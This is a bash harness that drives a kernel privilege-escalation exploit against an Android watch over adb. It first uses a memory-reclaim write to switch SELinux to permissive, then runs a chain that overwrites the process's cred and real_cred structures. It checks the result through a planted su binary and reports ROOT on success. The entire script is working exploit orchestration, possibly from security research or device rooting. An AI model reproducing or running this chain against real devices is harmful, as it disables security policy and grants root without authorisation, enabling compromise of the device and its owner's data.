#!/usr/bin/env bash
# afu_shot.sh <tag>   -- one AFU session, two measured shots, no reboot in between.
#
# The AFU budget is expensive (a reboot drops the watch back to BFU and needs the
# user's PIN), so this harness spends it on the experiment that carries the most
# information per crash:
#
#   shot 1: --w1-only           ONE prepare, ONE walk, oracle = /sys/fs/selinux/enforce
#                               (external, and the write is harmless: it only turns
#                                the policy off).  Crash => the reclaim missed.
#                               Landed => we are permissive AND the device is alive.
#   shot 2: full chain          W1 is already off, so this is ONE prepare + two walks
#                               (cred + real_cred on the same page), oracle = the
#                               child's uid via glroot.sock / su.
#
# Both shots use the SAME reclaim configuration, so shot 1 is a clean measurement of
# the per-prepare success probability and shot 2 is the payoff if it held.
#
# Env:
#   GL_BIN=./gl101                     binary in /data/local/tmp
#   GL_ENV="GHOSTLOCK_FLUSH=1 ..."     reclaim configuration
set -u
HERE="$(cd "$(dirname "$0")" && pwd)"
. "$HERE/dev.sh"
ds() { adb -s "$S" shell "$@" 2>/dev/null; }
TAG="${1:-afu}"
BIN="${GL_BIN:-./gl101}"
CFG="${GL_ENV:-GHOSTLOCK_FLUSH=1 GHOSTLOCK_PRESTEAL=0}"
L1="$HERE/afu_${TAG}_w1.log"
L2="$HERE/afu_${TAG}_chain.log"

st="$(dstate)"
echo ">>> state=$st"
case "$st" in
  *UNLOCKED*) ;;
  *) echo ">>> NOT AFU -- unlock the watch (PIN) first, then rerun"; exit 2 ;;
esac

echo ">>> am kill-all (frees ~200 MB; see round65 doc)"
ds "am kill-all" >/dev/null 2>&1
sleep 4
ds "/data/local/tmp/churn.sh 1 1500" | tr -d '\r'

echo ">>> shot 1: $BIN --w1-only  [$CFG]"
timeout 180 adb -s "$S" shell \
  "cd /data/local/tmp && GHOSTLOCK_TASK_LEAK=1 GHOSTLOCK_MAX_ATTEMPTS=1 $CFG $BIN --w1-only" \
  >"$L1" 2>&1
alive=0; adb devices 2>/dev/null | grep -q "^${S}[[:space:]]*device$" && alive=1
enf=""; [ "$alive" = 1 ] && enf="$(denforce)"
echo ">>> shot 1: alive=$alive enforce=${enf:-?}  (log $L1)"
if [ "$alive" != 1 ]; then echo ">>> VERDICT=CRASH@w1"; exit 3; fi
if [ "$enf" != "0" ]; then
  grep -a -E "churn|slab\]|reclaim:|payload ready|prepare_kernel_page" "$L1" | tail -8
  echo ">>> VERDICT=W1-MISS (device alive, page was ours? no write landed)"; exit 4
fi
echo ">>> W1 LANDED -- permissive"

echo ">>> shot 2: full chain ($BIN), W1 will be skipped as already permissive"
ds "rm -f /data/local/tmp/glroot.sock /data/local/tmp/glroot.info" >/dev/null 2>&1
timeout 180 adb -s "$S" shell \
  "cd /data/local/tmp && GHOSTLOCK_TASK_LEAK=1 GHOSTLOCK_MAX_ATTEMPTS=1 \
   GHOSTLOCK_CHILD_EXIT_SECS=45 GHOSTLOCK_W2_SECOND=realcred $CFG $BIN" >"$L2" 2>&1
alive=0; adb devices 2>/dev/null | grep -q "^${S}[[:space:]]*device$" && alive=1
echo ">>> shot 2: alive=$alive (log $L2)"
if [ "$alive" != 1 ]; then echo ">>> VERDICT=CRASH@chain"; exit 5; fi
su="$(timeout 25 adb -s "$S" shell \
      "/data/local/tmp/su -c 'echo G:\$(id -u):\$(getenforce)' 2>/dev/null" \
      | tr -d '\r' | grep -ao 'G:[0-9]*:[A-Za-z]*' | tail -1)"
echo ">>> su => ${su:-none}"
case "$su" in
  G:0:*) echo ">>> VERDICT=ROOT" ;;
  *)     echo ">>> VERDICT=no-root" ;;
esac
